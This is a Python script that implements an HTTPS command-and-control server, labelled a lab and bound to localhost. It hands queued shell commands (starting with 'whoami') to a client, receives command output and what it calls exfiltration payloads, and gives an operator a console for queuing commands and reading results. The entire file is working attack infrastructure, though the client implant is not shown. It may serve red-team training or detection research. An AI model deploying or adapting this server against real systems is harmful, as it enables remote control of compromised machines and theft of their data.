#!/usr/bin/env python3
"""
HTTPS C2 lab server on 127.0.0.1:8443.

- GET  /api/v1/task   : returns the next pending command (or empty body if none)
- POST /api/v1/result : receives command output / exfiltration payload from the client
- GET  /health        : simple status check
"""
import datetime
import http.server
import json
import ssl
import sys
import threading

HOST, PORT = "127.0.0.1", 8443
CERT, KEY = "cert.pem", "key.pem"

STATE_LOCK = threading.Lock()
PENDING_COMMANDS = ["whoami"]
RESULTS_LOG = []


def log_line(msg: str) -> None:
    ts = datetime.datetime.now().isoformat(timespec="seconds")
    sys.stderr.write(f"[{ts}] {msg}\n")
    sys.stderr.flush()


class C2LabHandler(http.server.BaseHTTPRequestHandler):
    server_version = "C2Lab/1.1"

    def _send_text(self, status_code: int, text: str, content_type: str = "text/plain; charset=utf-8") -> None:
        raw = text.encode("utf-8")
        self.send_response(status_code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_GET(self) -> None:
        cipher = self.connection.cipher()
        path = self.path.split("?", 1)[0]

        if path == "/api/v1/task":
            with STATE_LOCK:
                cmd = PENDING_COMMANDS.pop(0) if PENDING_COMMANDS else ""
            log_line(f"GET {self.path} from {self.client_address} ({cipher[1]}/{cipher[0]}) -> cmd={cmd!r}")
            self._send_text(200, cmd)
        elif path == "/health":
            with STATE_LOCK:
                snapshot = {
                    "pending_commands": list(PENDING_COMMANDS),
                    "results_count": len(RESULTS_LOG),
                }
            self._send_text(200, json.dumps(snapshot, indent=2), "application/json; charset=utf-8")
        else:
            log_line(f"GET unknown path {self.path} -> 404")
            self._send_text(404, "not found\n")

    def do_POST(self) -> None:
        cipher = self.connection.cipher()
        path = self.path.split("?", 1)[0]
        length = int(self.headers.get("Content-Length", "0"))
        raw_body = self.rfile.read(length) if length > 0 else b""
        decoded = raw_body.decode("utf-8", errors="replace")

        if path == "/api/v1/result":
            entry = {
                "received_at": datetime.datetime.now().isoformat(timespec="seconds"),
                "client": f"{self.client_address[0]}:{self.client_address[1]}",
                "tls_version": cipher[1] if cipher else None,
                "cipher": cipher[0] if cipher else None,
                "bytes": len(raw_body),
                "payload": decoded,
            }
            with STATE_LOCK:
                RESULTS_LOG.append(entry)
            log_line(f"POST {self.path} ({len(raw_body)} bytes) <- {decoded!r}")
            self._send_text(200, "result accepted\n")
        else:
            log_line(f"POST unknown path {self.path} -> 404")
            self._send_text(404, "not found\n")

    def log_message(self, fmt: str, *args) -> None:
        return


def console_queue_loop() -> None:
    while True:
        try:
            line = input().strip()
        except EOFError:
            return
        if not line:
            continue
        if line == "/results":
            with STATE_LOCK:
                print(json.dumps(RESULTS_LOG, indent=2, ensure_ascii=False))
        elif line.startswith("/queue "):
            cmd = line[len("/queue "):].strip()
            if cmd:
                with STATE_LOCK:
                    PENDING_COMMANDS.append(cmd)
                log_line(f"Queued command: {cmd!r}")
        else:
            log_line("Commands: /queue <cmd> | /results")


def main() -> None:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(certfile=CERT, keyfile=KEY)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2

    httpd = http.server.ThreadingHTTPServer((HOST, PORT), C2LabHandler)
    httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)

    threading.Thread(target=console_queue_loop, daemon=True).start()

    log_line(f"HTTPS C2 Lab Server listening on https://{HOST}:{PORT} (TLS min={ctx.minimum_version.name})")
    log_line("Type '/queue <cmd>' to push a command or '/results' to inspect received payloads.")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        log_line("Server stopped.")
    finally:
        httpd.server_close()


if __name__ == "__main__":
    main()
